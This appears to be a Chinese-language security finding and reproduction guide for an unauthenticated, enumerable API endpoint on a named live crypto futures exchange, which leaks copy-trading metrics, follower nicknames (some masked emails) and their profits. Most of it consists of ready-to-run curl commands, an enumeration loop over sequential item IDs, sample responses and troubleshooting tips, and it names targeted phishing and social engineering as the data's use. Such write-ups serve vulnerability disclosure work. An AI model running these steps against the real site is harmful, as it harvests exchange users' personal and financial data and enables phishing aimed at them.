# futures.zke.com /fe-co-api/common/follow/kol_detail 匿名可读跟单关系

## 一句话
`GET /fe-co-api/common/follow/kol_detail?itemId=<N>` 完全无鉴权。按自增 itemId 可枚举所有跟单项目，
回吐项目跟单指标 + 前三名跟随者昵称（部分为掩码邮箱）与个人跟单盈亏；而消费同一数据的前端
`copyDetail` 路由在 SPA 里被标记 `mustLogin:!0`。

## 前置条件
- `https://futures.zke.com` 443 可达。
- 零凭据：不需要 Cookie / Authorization / exchange-token / 签名 / 特定 UA。
- 执行机有系统代理/TUN 时 `curl` 一律加 `--noproxy '*'`，否则可能拿到代理页或缓存（最大假阴性来源）。
- 只读、串行 ≥1s。

## Step 1 · 一发定性（itemId=8 基线）
```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" \
  'https://futures.zke.com/fe-co-api/common/follow/kol_detail?itemId=8'
```
实测响应（掩码/示例值）：
```json
{"code":"0","msg":"Succeeded","msgData":null,"succ":true,
 "data":{"followDay":3,"followAmount":800.87,"followScale":0.0,"followProfit":-3.06,
         "followType":0,"followNumber":100,"currentNumber":0,"shareRate":0.3,"totalNumber":2,
         "followUser":[{"image":"","nikeName":"zhu***@gmail.com","sort":null,"followProfit":-0.08},
                       {"image":"https://<cdn>/...png","nikeName":"<nickname_B>","sort":null,"followProfit":-2.97}],
         "coinList":[{"coin":"USDT","rate":1.0}]}}
```
判据：HTTP 200 + `code == "0"` + `data.followUser[]` 中每项含 `nikeName` 与 `followProfit`。

## Step 2 · 可枚举性（itemId 递增）
```bash
for i in $(seq 1 20) 100; do
  printf '%s ' "$i"
  curl -sS --noproxy '*' -A "$ARTEX_UA" \
    "https://futures.zke.com/fe-co-api/common/follow/kol_detail?itemId=$i" \
    -w ' [%{http_code} %{size_download}]\n' -o "kol_$i.json"
  sleep 1
done
```
实测：itemId=1..20 与 100 全部 `code 0`，且各项目数据互不相同（itemId=100 回吐另一批三名跟随者及其 followProfit），
说明 itemId 是连续自增的业务主键，可整站枚举。

## Step 3 · 负向对照（排除"泛化返回"这一误判）
```bash
curl -sS --noproxy '*' 'https://futures.zke.com/fe-co-api/common/follow/kol_detail?itemId=999999'
# → {"code":"400015","msg":"The follow-up project has been closed","data":null}
curl -sS --noproxy '*' 'https://futures.zke.com/fe-co-api/common/follow/kol_detail?itemId=0'
curl -sS --noproxy '*' 'https://futures.zke.com/fe-co-api/common/follow/kol_detail?itemId=-1'
# → 同上 400015
curl -sS --noproxy '*' 'https://futures.zke.com/fe-co-api/common/follow/kol_detail?itemId=abc'
# → 200002（参数类型错）
```
只有真实存在的 itemId 才 200/code 0 → 证明读到的是真实项目的真实数据。

## Step 4 · 前端登录门佐证（后端与前端判据不一致）
```bash
curl -sS --noproxy '*' 'https://futures.zke.com/futures/js/co-index.<hash>.js' \
  | grep -o 'path:"copyDetail"[^}]*}'
# …{path:"copyDetail",name:"copyDetail",meta:{theme:"homeOther",hideFooter:"false",
#    pageTitle:"copyDetail",mustLogin:!0}}…
```
`copyDetailHistory` 同样 `mustLogin:!0`；匿名可访问的跟单广场 `copyTradingFuturesPlaza` 无 mustLogin
（列表公开是设计内的，详情页要求登录）。后端对应 API 却匿名可读 → 非预期访问。

## Step 5 · 确认暴露面固定（别白试参数）
itemId=8 追加 `uid=1&userId=1&kolUid=1&status=1&all=1&full=1&type=1&hidden=true&pageSize=1000`
共 11 档，响应全部与基线**逐字节同长**（len=542）、数据不变。
伪造 `exchange-token: <64 个 a>` 与完全匿名请求的响应一致 → handler 不读认证头（不是"token 无效被忽略"，是根本没接）。

## 影响边界（如实记录，避免夸大）
- **拿到**：跟单项目指标（followDay/followAmount/followNumber/shareRate/totalNumber）、
  前三名跟随者 `nikeName`（部分直接是掩码邮箱，如 `zhu***@gmail.com`、`m18***@163.com`）与 `followProfit`。
- **未拿到**：持仓方向 / 开仓价 / 数量 / 未实现盈亏。
  `GET /fe-co-api/common/follow/kol_position_part_contract_list?itemId=N` 只返回
  `[{"id":..,"contractName":"BTCUSDT"},...]`，无持仓内容；`broker_config` 只回
  numberLimit/shareLimit/reviewStatus/followStatus 与公共协议 URL，无第三方密钥/回调地址。
- 用途：跟单身份与关系图谱测绘 + 针对性钓鱼/社工（掩码邮箱 + 昵称 + 盈亏画像）。

## 失败时的常见原因 / 证伪条件
1. 走平台代理 → 拿到缓存/拦截页：加 `--noproxy '*'`，python 用 `trust_env=False`。
2. Host/SNI 不对（同 zone 多 vhost）→ 保留 `Host: futures.zke.com`，必要时 `--resolve futures.zke.com:443:<源站IP>`。
3. 直接把 `itemId=100` 的非 0 返回当接口下线 → 先跑 itemId=8 基线再判断。
4. 证伪条件：若匿名与持有效会话返回的数据不一致，或 itemId 不可枚举，
   或跟随者字段在公开广场页面也原样展示给未登录访客（即设计公开），则应下调影响。
   本轮历史 canary token 全部过期（10002），未构造有效会话档，仅以伪造 token 证明 handler 对认证头不敏感。